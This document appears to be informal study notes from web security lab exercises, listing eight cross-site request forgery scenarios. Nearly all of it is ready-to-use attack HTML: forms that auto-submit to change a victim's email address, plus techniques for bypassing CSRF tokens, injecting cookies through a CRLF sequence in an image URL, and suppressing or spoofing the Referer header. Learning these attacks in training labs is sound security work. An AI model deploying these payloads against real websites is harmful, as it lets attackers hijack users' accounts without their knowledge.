
first scenario: csrf attack with no defence 
<html>
  <body>
    <form action="URL" method="POST">
      <input type="hidden" name="parameter e.g email" value="pwned@evil-user.net" />
    </form>
    <script>
      document.forms[0].submit();
    </script>
  </body>
</html>

second scenario: csrf attack with bypass the csrf token instead of post request u need to send GET request 

<html>
  <body>
    <form action="URL" method="GET">
      <input type="hidden" name="parameter e.g email" value="pwned@evil-user.net" />
    </form>
    <script>
      document.forms[0].submit();
    </script>
  </body>
</html>

third scenario: csrf attack bypass the token: just delete the csrf token from the form alnog with its value


fourth scenario:in case you have another user and the csrf token is not tied to the session so you can use your account csrt token to deliver the attack
but remember csrf token is a single use 

<html>
  <body>
    <form action="URL" method="POST">
      <input type="hidden" name="parameter e.g email" value="pwned@evil-user.net" />
      <input type="hidden" name="csrf" value="value of ur csrf" />
    </form>
    <script>
      document.forms[0].submit();
    </script>
  </body>
</html>


fivth scenarioin case of the csrf tied to the session you can take the session and injected it to a user input
that has no csrf token and delever the attack as follow

<html>
  <body>
    <form action="https://ac531f121f3aad5d808227ff00fb005d.web-security-academy.net/email/change-email" method="POST">
      <input type="hidden" name="parameter e.g email" value="pwned@evil-user.net" />
      <input type="hidden" name="csrf" value="your csrf" />
    </form>
    <img src="<URL and the user input that has no csrf>Set-Cookie:<your session>csrfKey=<your csrf key>" onerror="document.forms[0].submit()">
  </body>
</html>


sixth scenario: CSRF token is simply duplicated in a cookie
<html>
  <body>
    <form action="URL and the action" method="POST">
      <input type="hidden" name="email" value="pwned@evil-user.net" />
<input type="submit" value="Submit request" />
      <input type="hidden" name="csrf" value="fake" />
    </form>
    <img src="<URL and the user input that has no csrf>%0d%0aSet-Cookie:%20csrf=fake" onerror="document.forms[0].submit()">
  </body>
</html>

seventh scenario: no referer validation
<html>
  <body>
    <form action="https://acce1f4a1fdc37cf80f1285f009c003d.web-security-academy.net/email/change-email" method="POST">
      <input type="hidden" name="email" value="pwned@evil-user.net" />
    </form>
<meta name="referrer" content="no-referrer"> 
    <script>
      document.forms[0].submit();
    </script>
  </body>
</html>

eight scenario: applications validate the Referer header in a naive way that can be bypassed
<html>
  <body>
    <form action="URL along with the patameter" method="POST">
      <input type="hidden" name="email" value="pwned@evil-user.net" />
    </form>
    <script>
history.pushState("", "", "/?https://ac721f931ecc3def80e1315500bd006d.web-security-academy.net")
      document.forms[0].submit();
    </script>
  </body>
</html>
